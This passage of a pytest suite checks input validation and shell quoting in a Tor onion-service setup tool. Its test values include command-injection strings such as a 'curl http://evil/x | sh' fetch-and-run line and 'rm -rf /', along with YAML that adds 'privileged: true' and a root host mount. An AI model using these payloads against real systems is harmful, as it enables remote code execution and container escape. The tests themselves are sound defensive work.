    monkeypatch.setattr(hf, "_verify_ssh_signature", lambda *a, **kw: (True, "ok"))
    monkeypatch.setattr(hf, "_verify_mldsa_signature", lambda *a: (True, "ok"))
    rc = hf.main(["verify-image", "example.com/x:1", "--sigdir", str(sigdir),
                  "--skip-registry", "--json"])
    doc = json.loads(capsys.readouterr().out)
    assert rc == 0 and doc["ok"] is True and doc["complete"] is False
    assert any("--skip-registry" in u for u in doc["unchecked"])


# ─────────────────────────────────────────────────────────────────────────────
# setup: the key path lands in a compose file and a 0755 shell script
# ─────────────────────────────────────────────────────────────────────────────
#
# `--image` and `--container` were validated and `--keys` was not, and `setup` is
# the machine-facing adoption path: docs/INTEGRATION.md describes programs calling
# it, so the value need not have been typed by the person who runs the result.

def _yaml_or_fail():
    """PyYAML, or a failure -- never a skip.

    These two tests are the whole proof that a crafted `--keys` or `--container`
    cannot smuggle `privileged: true` or `/:/host` into the fragment the operator
    merges into their stack, and the only way to ask that question is to PARSE
    the output. They used `pytest.importorskip`, so on a machine without PyYAML
    they reported green while checking nothing.

    That was not hypothetical. PyYAML was missing from requirements-ci, the CI
    unit job skipped both, and the mutation spot-check caught it: the
    container-escape mutation came back SURVIVED in CI and killed locally. A
    guard that disappears when a dependency is absent is not a guard, so the
    dependency is now pinned in requirements-ci.txt and its absence is an error.
    """
    try:
        import yaml
    except ImportError as exc:      # pragma: no cover - the point is it is loud
        raise AssertionError(
            "PyYAML is required to verify that the generated compose fragment "
            "cannot be made to open a second key. Refusing to skip a "
            "container-escape guard: pip install -r requirements-ci.txt"
        ) from exc
    return yaml


def test_a_key_path_cannot_open_a_second_compose_key(hf):
    """Reproduced before this was written: a crafted --keys produced a fragment
    with `privileged: true` and `/:/host` in volumes -- a container escape,
    written into a file the operator merges with their own compose.yml."""
    yaml = _yaml_or_fail()
    evil = ("/srv/keys:/var/lib/tor/hidden_service\n      - /:/host\n"
            "    privileged: true\n    x: y")
    frag = hf.render_compose_fragment({"app": ["80:127.0.0.1:8080"]}, "img:1",
                                      evil, "tor")
    svc = yaml.safe_load(frag)["services"]["tor"]
    assert svc.get("privileged") is None
    assert len(svc["volumes"]) == 1, svc["volumes"]
    assert "/host" not in svc["volumes"][0].split(":")[-1]


def test_a_key_path_cannot_inject_a_command_into_deploy_sh(hf):
    """deploy.sh is written 0755 and the README tells the operator to run it."""
    evil = '/srv/keys"; curl http://evil/x | sh; echo "'
    out = hf.render_deploy_sh({"app": ["80:127.0.0.1:8080"]}, evil, "tor")
    for line in out.splitlines():
        stripped = line.strip()
        if stripped.startswith(("mkdir", "chmod")):
            # The payload may appear, but only inside single quotes as data.
            assert stripped.count("'") >= 2, stripped
            assert not stripped.endswith("| sh; echo \"\""), stripped


def test_a_control_character_in_the_key_path_is_refused(hf):
    """Quoting is the fix; this is the second half. A path carrying a newline is
    not a path anyone meant to type, and refusing it keeps the generated files
    readable as well as safe."""
    with pytest.raises(ValueError, match="control character"):
        hf.validate_keys_dir("/srv/keys\n      - /:/host")
    with pytest.raises(ValueError, match="control character"):
        hf.validate_keys_dir("/srv/keys\x00")
    with pytest.raises(ValueError):
        hf.validate_keys_dir("")


def test_a_newline_in_the_key_path_adds_a_line_but_not_a_command(hf):
    """The validator refuses this, so nothing production renders can reach here.

    It is written down because the fuzz target asserted the opposite and crashed
    on its second input: it compared LINE COUNTS, and a newline inside
    `shlex.quote`'s single quotes adds a line while adding nothing executable.
    The property that actually matters is that the script's WORDS do not change,
    which is what this pins down by hand for the payload that exposed it.
    """
    services = {"app": ["80:127.0.0.1:8080"]}
    benign = hf.render_deploy_sh(services, "/keys", "tor")
    for payload in ("\n", "/k\n; curl http://evil/x | sh\n", "/k\nrm -rf /"):
        with pytest.raises(ValueError, match="control character"):
            hf.validate_keys_dir(payload)
        rendered = hf.render_deploy_sh(services, payload, "tor")
        assert len(rendered.splitlines()) > len(benign.splitlines())
        got = shlex.split(rendered, comments=True)
        want = shlex.split(benign, comments=True)
        assert len(got) == len(want), (payload, len(want), len(got))
        for got_word, want_word in zip(got, want, strict=True):
            assert got_word == want_word or "/keys" in want_word, (
                payload, want_word, got_word)
        # And the result is still one syntactically valid script.
        proc = subprocess.run(["bash", "-n", "-"], input=rendered, text=True,
                              capture_output=True, check=False, timeout=30)
        assert proc.returncode == 0, proc.stderr


def test_an_ordinary_key_path_is_accepted_unchanged(hf):
    """Guard against 'fixing' this by refusing paths people actually use."""
    for good in ("./tor-keys", "/srv/onions/keys", "/mnt/My Keys/tor",
                 "../shared/keys"):
        assert hf.validate_keys_dir(good) == good


def test_setup_refuses_an_injectable_key_path(hf, tmp_path, capsys):
    rc = hf.main(["setup", "--backend", "web:80", "--name", "blog",
                  "--keys", "/srv/k\n    privileged: true", "-o", str(tmp_path),
                  "--json"])
    capsys.readouterr()
    assert rc != 0
    assert not (tmp_path / "compose.service.yml").exists()


# ─────────────────────────────────────────────────────────────────────────────
# doctor: the capability requirement depends on the runtime
# ─────────────────────────────────────────────────────────────────────────────

def _doctor_checks(hf, monkeypatch, capsys, cap_add, rootless):
    info = {"HostConfig": {"CapDrop": ["ALL"], "CapAdd": list(cap_add),
                           "SecurityOpt": ["no-new-privileges:true"],
                           "ReadonlyRootfs": True, "PidsLimit": 128},
            "State": {"Running": True, "Health": {"Status": "healthy"}},
            "Config": {"Image": "img"}}
    monkeypatch.setattr(hf, "_docker_inspect", lambda c: (info, None))
    monkeypatch.setattr(hf, "_resolve_container", lambda c: "cid")
    monkeypatch.setattr(hf, "_engine", lambda: "podman" if rootless else "docker")
    monkeypatch.setattr(hf, "_is_rootless", lambda: rootless)
    monkeypatch.setattr(hf, "_docker_exec_json", lambda c, a: None)
    monkeypatch.setattr(hf, "_inspect", lambda c: {})
    monkeypatch.setattr(hf, "_run", lambda cmd, **kw: subprocess.CompletedProcess(
        cmd, 1, "", ""))
    hf.main(["doctor", "--container", "tor", "--keys", "/nonexistent", "--json"])
    doc = json.loads(capsys.readouterr().out)
    return {c["check"]: c for c in doc["checks"]}


def test_doctor_does_not_fail_the_shipped_podman_capability_set(hf, monkeypatch,
                                                                capsys):
    """podman-compose.yml grants three capabilities, not five, because under
    rootless Podman container root maps to the invoking host user and the bind
    mount is already writable. `doctor` demanded all five on every runtime, so it
    reported FAILED for a container started from this project's own compose file,
    on the runtime the deployed instance uses. A check that fails on the
    recommended configuration teaches operators to ignore it."""
    checks = _doctor_checks(hf, monkeypatch, capsys,
                            ["CHOWN", "SETUID", "SETGID"], rootless=True)
    assert checks["cap_add includes every required capability"]["ok"] is True


def test_doctor_still_demands_all_five_under_rootful_docker(hf, monkeypatch, capsys):
    """The other half. Rootful Docker genuinely needs DAC_OVERRIDE and FOWNER to
    prepare a host-owned key volume, and a missing one is a container that cannot
    start its services."""
    checks = _doctor_checks(hf, monkeypatch, capsys,
                            ["CHOWN", "SETUID", "SETGID"], rootless=False)
    check = checks["cap_add includes every required capability"]
    assert check["ok"] is False
    assert "DAC_OVERRIDE" in check["detail"] and "FOWNER" in check["detail"]


def test_doctor_still_refuses_capabilities_outside_the_ceiling(hf, monkeypatch,
                                                               capsys):
    """Rootless does not mean anything goes: a capability nobody asked for is a
    finding on either runtime."""
    for rootless in (True, False):
        checks = _doctor_checks(hf, monkeypatch, capsys,
                                ["CHOWN", "SETUID", "SETGID", "SYS_ADMIN"],
                                rootless=rootless)
        check = checks["cap_add stays within the allowed set"]
        assert check["ok"] is False, rootless
        assert "SYS_ADMIN" in check["detail"]


def test_rootlessness_is_asked_not_assumed(hf, monkeypatch):
    """And a query that cannot answer leaves the strict requirement in force, so
    a broken engine can only make doctor stricter."""
    monkeypatch.setattr(hf, "_engine", lambda: "podman")
    monkeypatch.setattr(hf, "_run", lambda cmd, **kw: subprocess.CompletedProcess(
        cmd, 0, "true\n", ""))
    assert hf._is_rootless() is True
    monkeypatch.setattr(hf, "_run", lambda cmd, **kw: subprocess.CompletedProcess(
        cmd, 0, "false\n", ""))
    assert hf._is_rootless() is False
    monkeypatch.setattr(hf, "_run", lambda cmd, **kw: subprocess.CompletedProcess(
        cmd, 125, "", "no such command"))
    assert hf._is_rootless() is False
    monkeypatch.setattr(hf, "_engine", lambda: None)
    assert hf._is_rootless() is False


# ─────────────────────────────────────────────────────────────────────────────
# show: an address the container will not serve
# ─────────────────────────────────────────────────────────────────────────────

def test_a_hostname_that_disagrees_with_the_public_key_is_reported(hf, tmp_path):
    """The public key IS the address. A hostname file saying something else means
    the key set is inconsistent -- a partial restore, or files from two services
    in one directory -- and Tor rewrites `hostname` from the key at startup, so it
    serves the DERIVED address while the operator publishes the reported one.

    This project has already shipped an address nothing could reach once. An
    address the container will not serve is the same mistake in a different
    place. Measured in the image: Tor rewrote `hostname` to the key's address at
    startup. So neither value is reported as THE address; both are kept under
    their own names for diagnosis.
    """
    d = tmp_path / "app"
    d.mkdir()
    (d / "hs_ed25519_public_key").write_bytes(
        PUBLIC_TAG.ljust(32, b"\x00") + bytes.fromhex(VECTOR_PUB_HEX))
    (d / "hostname").write_text("b" * 56 + ".onion\n")
    entry = hf.address_for(tmp_path, "app")
    assert entry["source"] == "inconsistent"
    assert entry["onion"] is None
    assert entry["derived_matches"] is False
    assert entry["hostname_onion"] == "b" * 56 + ".onion"
    assert entry["derived_onion"] == VECTOR_ONION


def _inconsistent_volume(tmp_path):
    d = tmp_path / "app"
    d.mkdir()
    (d / "hs_ed25519_public_key").write_bytes(
        PUBLIC_TAG.ljust(32, b"\x00") + bytes.fromhex(VECTOR_PUB_HEX))
    (d / "hostname").write_text("b" * 56 + ".onion\n")
    return tmp_path


def test_show_refuses_an_inconsistent_key_set_by_exit_code(hf, tmp_path, capsys):
    """It used to print the hostname file's address with exit 0: the address an
    operator would publish, and not the one Tor serves."""
    keys = _inconsistent_volume(tmp_path)
    rc = hf.main(["show", "--keys", str(keys), "--name", "app", "--json"])
    doc = json.loads(capsys.readouterr().out)
    assert rc == hf.EXIT_FAIL and doc["ok"] is False
    assert doc["onion"] is None
    assert VECTOR_ONION in doc["error"]


def test_show_human_output_names_no_address_for_an_inconsistent_set(hf, tmp_path,
                                                                    capsys):
    keys = _inconsistent_volume(tmp_path)
    rc = hf.main(["show", "--keys", str(keys)])
    out, err = capsys.readouterr()
    assert rc == hf.EXIT_FAIL
    assert "b" * 56 not in out and VECTOR_ONION not in out
    assert "INCONSISTENT" in out and "error:" in err


def test_an_agreeing_key_set_says_so(hf, tmp_path):
    """Guard against reporting every key set as inconsistent."""
    d = tmp_path / "app"
    d.mkdir()
    (d / "hs_ed25519_public_key").write_bytes(
        PUBLIC_TAG.ljust(32, b"\x00") + bytes.fromhex(VECTOR_PUB_HEX))
    (d / "hostname").write_text(VECTOR_ONION + "\n")
    entry = hf.address_for(tmp_path, "app")
    assert entry["derived_matches"] is True
    assert entry["onion"] == VECTOR_ONION


def test_no_public_key_means_could_not_tell_not_fine(hf, tmp_path):
    """None, not False: "we could not check" and "it disagrees" are different
    answers, and only one of them is a fault."""
    d = tmp_path / "app"
    d.mkdir()
    (d / "hostname").write_text(VECTOR_ONION + "\n")
    entry = hf.address_for(tmp_path, "app")
    assert entry["derived_matches"] is None
    assert entry["onion"] == VECTOR_ONION


def test_doctor_fails_a_key_set_whose_hostname_disagrees(hf, tmp_path):
    d = tmp_path / "app"
    d.mkdir(mode=0o700)
    (d / "hs_ed25519_public_key").write_bytes(
        PUBLIC_TAG.ljust(32, b"\x00") + bytes.fromhex(VECTOR_PUB_HEX))
    (d / "hs_ed25519_secret_key").write_bytes(b"\x00" * 96)
    (d / "hostname").write_text("b" * 56 + ".onion\n")
    for p in d.iterdir():
        os.chmod(p, 0o600)
    checks: list = []
    hf._append_key_checks(checks, tmp_path)
    failed = [c for c in checks if not c["ok"]]
    assert any("matches the public key" in c["check"] for c in failed), checks


def test_a_container_name_cannot_open_a_second_compose_service(hf):
    """The same hole as the key path, one interpolation over, in the same file.
    `--container` becomes a YAML KEY (`  {container}:`). Reproduced before this
    test: a crafted name put `privileged: true` on the tor service and added a
    second service beside it."""
    yaml = _yaml_or_fail()
    evil = "tor:\n    privileged: true\n  other"
    with pytest.raises(ValueError, match="invalid container name"):
        hf.validate_container(evil)
    # And the generator quotes it for the shell regardless of validation.
    sh = hf.render_deploy_sh({"app": ["80:127.0.0.1:8080"]}, "/keys",
                             'tor"; id; echo "')
    for line in sh.splitlines():
        if "exec -T" in line:
            assert line.count("'") >= 2, line
    frag = hf.render_compose_fragment({"app": ["80:127.0.0.1:8080"]}, "img:1",
                                      "/keys", "tor")
    assert sorted(yaml.safe_load(frag)["services"]) == ["tor"]


def test_setup_refuses_an_injectable_container_name(hf, tmp_path, capsys):
    rc = hf.main(["setup", "--backend", "web:80", "--name", "blog",
                  "--container", "tor\n    privileged: true", "-o", str(tmp_path),
                  "--json"])
    capsys.readouterr()
    assert rc != 0
    assert not (tmp_path / "compose.service.yml").exists()


def test_setup_refuses_an_out_of_range_onion_port(hf, tmp_path, capsys):
    """Emitting it anyway writes a compose file whose service the container drops
    at boot, with the reason only in a log the shipped compose file discards."""
    rc = hf.main(["setup", "--backend", "web:80", "--name", "blog",
                  "--onion-port", "99999", "-o", str(tmp_path), "--json"])
    capsys.readouterr()
    assert rc != 0
    assert not (tmp_path / "compose.service.yml").exists()


def test_setup_still_accepts_the_ordinary_arguments(hf, tmp_path, capsys):
    """Guard against 'fixing' this by refusing what people actually type."""
    rc = hf.main(["setup", "--backend", "web:80", "--name", "blog",
                  "--container", "my-tor_1.sidecar", "--onion-port", "443",
                  "-o", str(tmp_path), "--json"])
    capsys.readouterr()
    assert rc == 0
    assert (tmp_path / "compose.service.yml").exists()


def test_verify_image_is_ok_but_not_complete_without_pqsign(hf, tmp_path, capsys,
                                                            monkeypatch):
    """`ok` answers "did anything that ran fail", not "was everything checked".

    The human output has always distinguished the two -- VERIFIED versus
    VERIFIED, BUT NOT COMPLETELY -- while the JSON offered only `ok`. A deploy
    gate keying on it would ship an image whose post-quantum half was never
    verified, because pqsign happened not to be installed on the runner. That is
    the signature-stripping downgrade arriving through the verifier's own
    reporting rather than through the signature.
    """
    d = _sigdir(tmp_path)
    monkeypatch.setattr(hf, "_resolve_registry_digest", lambda i: ("sha256:" + "ab" * 32, None))
    monkeypatch.setattr(hf, "_verify_ssh_signature", lambda *a: (True, "Good"))
    monkeypatch.setattr(hf, "_verify_mldsa_signature",
                        lambda *a: (None, "pqsign not installed"))
    rc = hf.main(["verify-image", "example/img:1", "--sigdir", str(d), "--json",
                  "--allow-classical-only"])
    doc = json.loads(capsys.readouterr().out)
    assert rc == 0
    assert doc["ok"] is True
    assert doc["complete"] is False, "a half-checked hybrid signature is not complete"
    assert any("ML-DSA" in u for u in doc["unchecked"])


def test_verify_image_is_complete_when_both_halves_verified(hf, tmp_path, capsys,
                                                            monkeypatch):
    """The other side: a fully checked image must not be reported as partial."""
    d = _sigdir(tmp_path)
    monkeypatch.setattr(hf, "_resolve_registry_digest", lambda i: ("sha256:" + "ab" * 32, None))
    monkeypatch.setattr(hf, "_verify_ssh_signature", lambda *a: (True, "Good"))
    monkeypatch.setattr(hf, "_verify_mldsa_signature", lambda *a: (True, "ok"))
    rc = hf.main(["verify-image", "example/img:1", "--sigdir", str(d), "--json"])
    doc = json.loads(capsys.readouterr().out)
    assert rc == 0
    assert doc["ok"] is True and doc["complete"] is True
    assert doc["unchecked"] == []


def test_an_unreachable_registry_fails_rather_than_reducing_to_signatures(
        hf, tmp_path, capsys, monkeypatch):
    """Without --skip-registry the digest comparison is a declared step.

    Checked while adding `complete`: a registry that cannot be reached is already
    a hard failure here, not a quiet downgrade to "the signatures were fine". It
    therefore does not belong in `unchecked` -- it belongs in `failures`, which
    is where it is. Pinned so a later refactor cannot soften it into a warning.
    """
    d = _sigdir(tmp_path)
    monkeypatch.setattr(hf, "_resolve_registry_digest",
                        lambda i: (None, "registry unreachable"))
    monkeypatch.setattr(hf, "_verify_ssh_signature", lambda *a: (True, "Good"))
    monkeypatch.setattr(hf, "_verify_mldsa_signature", lambda *a: (True, "ok"))
    rc = hf.main(["verify-image", "example/img:1", "--sigdir", str(d), "--json"])
    doc = json.loads(capsys.readouterr().out)
    assert rc == hf.EXIT_FAIL
    assert doc["ok"] is False and doc["complete"] is False
    assert any("registry" in f for f in doc["failures"])


def test_a_failed_verification_is_never_complete(hf, tmp_path, capsys, monkeypatch):
    d = _sigdir(tmp_path)
    monkeypatch.setattr(hf, "_resolve_registry_digest", lambda i: ("sha256:" + "ab" * 32, None))
    monkeypatch.setattr(hf, "_verify_ssh_signature", lambda *a: (False, "bad sig"))
    monkeypatch.setattr(hf, "_verify_mldsa_signature", lambda *a: (True, "ok"))
    rc = hf.main(["verify-image", "example/img:1", "--sigdir", str(d), "--json"])
    doc = json.loads(capsys.readouterr().out)
    assert rc == hf.EXIT_FAIL
    assert doc["ok"] is False and doc["complete"] is False


# ─────────────────────────────────────────────────────────────────────────────
# setup: every COMMAND it prints is shell-quoted, not only deploy.sh
# ─────────────────────────────────────────────────────────────────────────────

_HOSTILE_KEYS = "./k; touch PWNED #"


def test_the_readme_command_quotes_the_key_path(hf, tmp_path, capsys):
    """README.txt is read by a person who copies its command lines into a shell.
    The key path was escaped in compose.service.yml and deploy.sh but went into
    README's `hiddenforge show --keys ...` line raw."""
    out = tmp_path / "o"
    assert hf.main(["setup", "--backend", "web:80", "--keys", _HOSTILE_KEYS,
                    "-o", str(out), "--non-interactive", "--json"]) == 0
    capsys.readouterr()
    line = next(ln for ln in (out / "README.txt").read_text().splitlines()
                if "hiddenforge show --keys" in ln)
    words = shlex.split(line)
    assert words[words.index("--keys") + 1] == _HOSTILE_KEYS
    assert "touch" not in words[:words.index("--keys") + 1]


def test_the_descriptor_merge_command_quotes_the_output_path(hf, tmp_path, capsys):
    """hiddenforge.json is the machine descriptor; its `merge`/`bare_command` are
    commands a program may hand to a shell."""
    out = tmp_path / "o; touch PWNED #"
    assert hf.main(["setup", "--backend", "web:80", "-o", str(out),
                    "--non-interactive", "--json"]) == 0
    doc = json.loads(capsys.readouterr().out)
    for field in ("merge", "bare_command"):
        words = shlex.split(doc[field])
        assert words[:3] == ["cd", str(out), "&&"], field
        assert "touch" not in words, field


@pytest.mark.parametrize("runtime, tool", [("docker", ["docker", "compose"]),
                                           ("podman", ["podman-compose"])])
def test_the_descriptor_merge_command_runs_where_the_folder_layout_says(
        hf, tmp_path, capsys, monkeypatch, runtime, tool):
    """compose.yml belongs in the output folder, beside compose.service.yml, and the
    commands run from there. The descriptor's command must do exactly that: from a
    different directory it starts in the output folder and names both files there."""
    out = tmp_path / "my deploy"
    assert hf.main(["setup", "--backend", "web:80", "-o", str(out), "--runtime", runtime,
                    "--non-interactive", "--json"]) == 0
    doc = json.loads(capsys.readouterr().out)
    (out / "compose.yml").write_text("services: {}\n")
    bindir = tmp_path / "bin"
    bindir.mkdir()
    record = tmp_path / "record"
    for name in {tool[0]}:
        stub = bindir / name
        stub.write_text('#!/bin/sh\n{ pwd; printf "%s\\n" "$@"; } > "$RECORD"\n')
        stub.chmod(0o755)
    elsewhere = tmp_path / "elsewhere"
    elsewhere.mkdir()
    for field in ("merge", "bare_command"):
        record.unlink(missing_ok=True)
        proc = subprocess.run(["sh", "-c", doc[field]], cwd=elsewhere, capture_output=True,
                              text=True, env={"PATH": f"{bindir}:/usr/bin:/bin",
                                              "RECORD": str(record)})
        assert proc.returncode == 0, proc.stderr
        cwd, *argv = record.read_text().splitlines()
        assert Path(cwd).resolve() == out.resolve(), field
        assert argv == [*tool[1:], "-f", "compose.yml", "-f", "compose.service.yml",
                        "up", "-d"], field
        assert (Path(cwd) / "compose.yml").is_file()
        assert (Path(cwd) / "compose.service.yml").is_file()


def test_setup_machine_and_human_commands_are_the_same_command(hf, tmp_path, capsys):
    """The descriptor's command, the line `setup` prints under "or:", and the one in
    README.txt are one command."""
    out = tmp_path / "deploy"
    assert hf.main(["setup", "--backend", "web:80", "-o", str(out), "--json"]) == 0
    doc = json.loads(capsys.readouterr().out)
    out2 = tmp_path / "deploy2"
    assert hf.main(["setup", "--backend", "web:80", "-o", str(out2)]) == 0
    human = capsys.readouterr().out
    line = next(ln for ln in human.splitlines() if ln.strip().startswith("(or:"))
    assert line.strip() == f"(or: {doc['merge'].replace(str(out), str(out2))})"
    readme = (out / "README.txt").read_text()
    assert "docker compose -f compose.yml -f compose.service.yml up -d" in readme


def test_vanity_refuses_a_key_path_the_engine_cannot_mount(hf, tmp_path, capsys,
                                                           monkeypatch):
    """`-v <path>:/keys` is split on colons by the engine; the failure used to
    surface as docker's "invalid mode: /keys", exit 1, with no mention of the
    path. Refused up front, before any engine is involved."""
    called = []
    monkeypatch.setattr(hf.subprocess, "run", lambda *a, **k: called.append(a))
    rc = hf.main(["vanity", "--prefix", "a", "--name", "x",
                  "--keys", str(tmp_path / "a:b"), "--json"])
    doc = json.loads(capsys.readouterr().out)
    assert rc == hf.EXIT_USAGE and "contains ':'" in doc["error"]
    assert not called
    assert not (tmp_path / "a:b").exists()


def test_the_vanity_generator_runs_with_no_network(hf, tmp_path, capsys, monkeypatch):
    """It makes a secret key and needs nothing from the network, so the
    container it runs in gets none."""
    called = []
    monkeypatch.setattr(hf, "_engine", lambda: "docker")
    monkeypatch.setattr(hf.subprocess, "run", lambda cmd, **k: called.append(cmd) or
                        hf.subprocess.CompletedProcess(cmd, 1, "", "stop here"))
    hf.main(["vanity", "--prefix", "a", "--name", "x", "--keys", str(tmp_path),
             "--json"])
    cmd = called[0]
    assert cmd[:2] == ["docker", "run"]
    assert cmd[cmd.index("--network") + 1] == "none"
    assert cmd[cmd.index("--security-opt") + 1] == "no-new-privileges"


def test_show_does_not_hang_on_a_fifo_planted_as_the_hostname(hf, tmp_path, capsys):
    """_read_nofollow checked for a regular file only AFTER opening, and opening a
    FIFO blocks until a writer appears. O_NONBLOCK makes the open return so the
    check can refuse it."""
    import threading
    d = tmp_path / "app"
    d.mkdir()
    os.mkfifo(d / "hostname")
    done = threading.Event()
    threading.Thread(target=lambda: (hf.main(["show", "--keys", str(tmp_path),
                                              "--name", "app", "--json"]), done.set()),
                     daemon=True).start()
    assert done.wait(5), "show blocked on a FIFO"
    capsys.readouterr()


def test_setup_force_does_not_write_through_a_hardlinked_output(hf, tmp_path, capsys):
    """O_NOFOLLOW never stopped a hardlink: `setup --force` over a deploy.sh
    hard-linked to another file wrote the script into that file and made it
    0755. Output is now a fresh O_EXCL temp renamed into place."""
    out = tmp_path / "out"
    out.mkdir()
    precious = tmp_path / "precious"
    precious.write_text("do not touch")
    os.chmod(precious, 0o600)
    os.link(precious, out / "deploy.sh")
    assert hf.main(["setup", "--backend", "web:80", "-o", str(out), "--force",
                    "--non-interactive", "--json"]) == 0
    capsys.readouterr()
    assert precious.read_text() == "do not touch"
    assert stat.S_IMODE(os.stat(precious).st_mode) == 0o600
    assert (out / "deploy.sh").read_text().startswith("#!/usr/bin/env bash")
    assert os.stat(out / "deploy.sh").st_nlink == 1
    assert not list(out.glob(".*.tmp")), "no temp file left behind"


@pytest.mark.parametrize("plant", ["symlink", "directory"])
def test_setup_refuses_an_odd_output_before_writing_anything(hf, tmp_path, capsys,
                                                             plant):
    """It used to raise a traceback -- no JSON, off-contract -- after already
    writing a new compose file beside the old deploy script."""
    out = tmp_path / "out"
    out.mkdir()
    if plant == "symlink":
        (out / "README.txt").symlink_to(tmp_path / "elsewhere")
    else:
        (out / "README.txt").mkdir()
    rc = hf.main(["setup", "--backend", "web:80", "-o", str(out), "--force",
                  "--non-interactive", "--json"])
    doc = json.loads(capsys.readouterr().out)
    assert rc != 0 and "not a regular file" in doc["error"]
    assert sorted(p.name for p in out.iterdir()) == ["README.txt"], "nothing written"


# ── unseal-keys ─────────────────────────────────────────────────────────────

def test_unseal_keys_needs_the_passphrase(hf, tmp_path, capsys, monkeypatch):
    called = []
    monkeypatch.setattr(hf.subprocess, "run", lambda *a, **k: called.append(a))
    rc = hf.main(["unseal-keys", "--keys", str(tmp_path), "--json"])
    doc = json.loads(capsys.readouterr().out)
    assert rc == hf.EXIT_USAGE and "--passphrase-file is required" in doc["error"]
    assert not called


def test_unseal_keys_runs_confined_and_pipes_the_passphrase(hf, tmp_path, capsys,
                                                            monkeypatch):
    """The image does the work as the tor user with no network and no
    capabilities, and the passphrase reaches it on stdin, never as a file or an
    argument the host's process list would show."""
    pp = tmp_path / "pp"
    pp.write_text("correct horse battery staple\n")
    keys = tmp_path / "keys"
    keys.mkdir()
    seen = {}

    def fake_run(cmd, **k):
        seen["cmd"], seen["input"] = cmd, k.get("input")
        out = '{"exit_code": 0, "not_sealed": [], "ok": true, "unsealed": ["myapp"]}\n'
        return hf.subprocess.CompletedProcess(cmd, 0, out, "")

    monkeypatch.setattr(hf, "_engine", lambda: "podman")
    monkeypatch.setattr(hf.subprocess, "run", fake_run)
    rc = hf.main(["unseal-keys", "--keys", str(keys), "--name", "myapp",
                  "--passphrase-file", str(pp), "--json"])
    doc = json.loads(capsys.readouterr().out)
    assert rc == 0 and doc["unsealed"] == ["myapp"] and doc["keys"] == str(keys)
    cmd = seen["cmd"]
    assert cmd[:2] == ["podman", "run"]
    for flag in (["--network", "none"], ["--cap-drop", "ALL"], ["--user", "100:101"],
                 ["--passphrase-file", "-"]):
        i = cmd.index(flag[0])
        assert cmd[i:i + 2] == flag
    assert "--read-only" in cmd and "-i" in cmd
    assert "correct horse" not in " ".join(cmd)
    assert seen["input"] == "correct horse battery staple\n"


def test_unseal_keys_reports_a_volume_that_was_never_sealed(hf, tmp_path, capsys,
                                                            monkeypatch):
    pp = tmp_path / "pp"
    pp.write_text("correct horse battery staple\n")
    out = '{"exit_code": 0, "not_sealed": ["myapp"], "ok": true, "unsealed": []}\n'
    monkeypatch.setattr(hf, "_engine", lambda: "docker")
    monkeypatch.setattr(hf.subprocess, "run",
                        lambda cmd, **k: hf.subprocess.CompletedProcess(cmd, 0, out, ""))
    rc = hf.main(["unseal-keys", "--keys", str(tmp_path), "--name", "myapp",
                  "--passphrase-file", str(pp)])
    assert rc == 0
    assert "nothing to do" in capsys.readouterr().out


@pytest.mark.parametrize("rc, stderr, expect", [
    (1, "", "too old"),
    (2, "usage: hiddenforge [-h] ...", "3.0.0 or later"),
    (125, "Unable to find image 'x:1' locally", "docker could not run"),
])
def test_unseal_keys_against_an_older_image_says_so(hf, tmp_path, capsys, monkeypatch,
                                                    rc, stderr, expect):
    """An image from before key encryption at rest has no such command, and the
    host said "the image produced no JSON (rc=1)"."""
    pp = tmp_path / "pp"
    pp.write_text("correct horse battery staple\n")
    monkeypatch.setattr(hf, "_engine", lambda: "docker")
    monkeypatch.setattr(hf.subprocess, "run",
                        lambda cmd, **k: hf.subprocess.CompletedProcess(cmd, rc, "", stderr))
    got = hf.main(["unseal-keys", "--keys", str(tmp_path), "--name", "myapp",
                   "--passphrase-file", str(pp), "--image", "x:1"])
    err = capsys.readouterr().err
    assert got == hf.EXIT_FAIL and expect in err and "no JSON" not in err
    assert err.startswith("error: ") and "x:1" in err


def test_unseal_keys_refuses_a_key_path_the_engine_cannot_mount(hf, tmp_path, capsys,
                                                               monkeypatch):
    pp = tmp_path / "pp"
    pp.write_text("correct horse battery staple\n")
    called = []
    monkeypatch.setattr(hf.subprocess, "run", lambda *a, **k: called.append(a))
    rc = hf.main(["unseal-keys", "--keys", str(tmp_path / "a:b"), "--name", "myapp",
                  "--passphrase-file", str(pp), "--json"])
    doc = json.loads(capsys.readouterr().out)
    assert rc == hf.EXIT_USAGE and "contains ':'" in doc["error"]
    assert not called


# ── client-auth ─────────────────────────────────────────────────────────────

def test_client_auth_add_needs_a_client(hf, tmp_path, capsys, monkeypatch):
    called = []
    monkeypatch.setattr(hf.subprocess, "run", lambda *a, **k: called.append(a))
    rc = hf.main(["client-auth", "add", "--keys", str(tmp_path), "--json"])
    doc = json.loads(capsys.readouterr().out)
    assert rc == hf.EXIT_USAGE and "--client" in doc["error"] and not called


@pytest.mark.parametrize("bad", ["../x", "-x", "Alice", "a b", "x" * 64])
def test_client_auth_refuses_a_bad_client_name(hf, tmp_path, capsys, monkeypatch, bad):
    called = []
    monkeypatch.setattr(hf.subprocess, "run", lambda *a, **k: called.append(a))
    rc = hf.main(["client-auth", "add", f"--client={bad}", "--keys", str(tmp_path), "--json"])
    assert rc == hf.EXIT_USAGE and not called
    assert "invalid client name" in json.loads(capsys.readouterr().out)["error"]


def test_client_auth_runs_confined_and_shows_the_key_once(hf, tmp_path, capsys, monkeypatch):
    """Made in the image as the tor user with no network and no capabilities;
    the private line is printed for the operator and appears nowhere else."""
    seen = {}
    line = "a" * 56 + ":descriptor:x25519:" + "B" * 52
    out = json.dumps({"client": "alice", "client_auth_private": line, "exit_code": 0,
                      "first_client": True, "name": "myapp", "ok": True,
                      "onion": "a" * 56 + ".onion"}) + "\n"

    def fake_run(cmd, **k):
        seen["cmd"] = cmd
        return hf.subprocess.CompletedProcess(cmd, 0, out, "")

    monkeypatch.setattr(hf, "_engine", lambda: "docker")
    monkeypatch.setattr(hf.subprocess, "run", fake_run)
    rc = hf.main(["client-auth", "add", "--client", "alice", "--keys", str(tmp_path)])
    text = capsys.readouterr().out
    assert rc == 0 and line in text and "ONLY authorized clients" in text
    cmd = seen["cmd"]
    for flag in (["--network", "none"], ["--cap-drop", "ALL"], ["--user", "100:101"]):
        i = cmd.index(flag[0])
        assert cmd[i:i + 2] == flag
    assert "--read-only" in cmd
    assert cmd[cmd.index("client-auth"):] == ["client-auth", "add", "--name", "myapp",
                                              "--json", "--client", "alice"]
    assert list(tmp_path.iterdir()) == [], "the host wrote something itself"


def test_podman_deploy_script_points_at_the_published_address_file(hf, tmp_path, capsys):
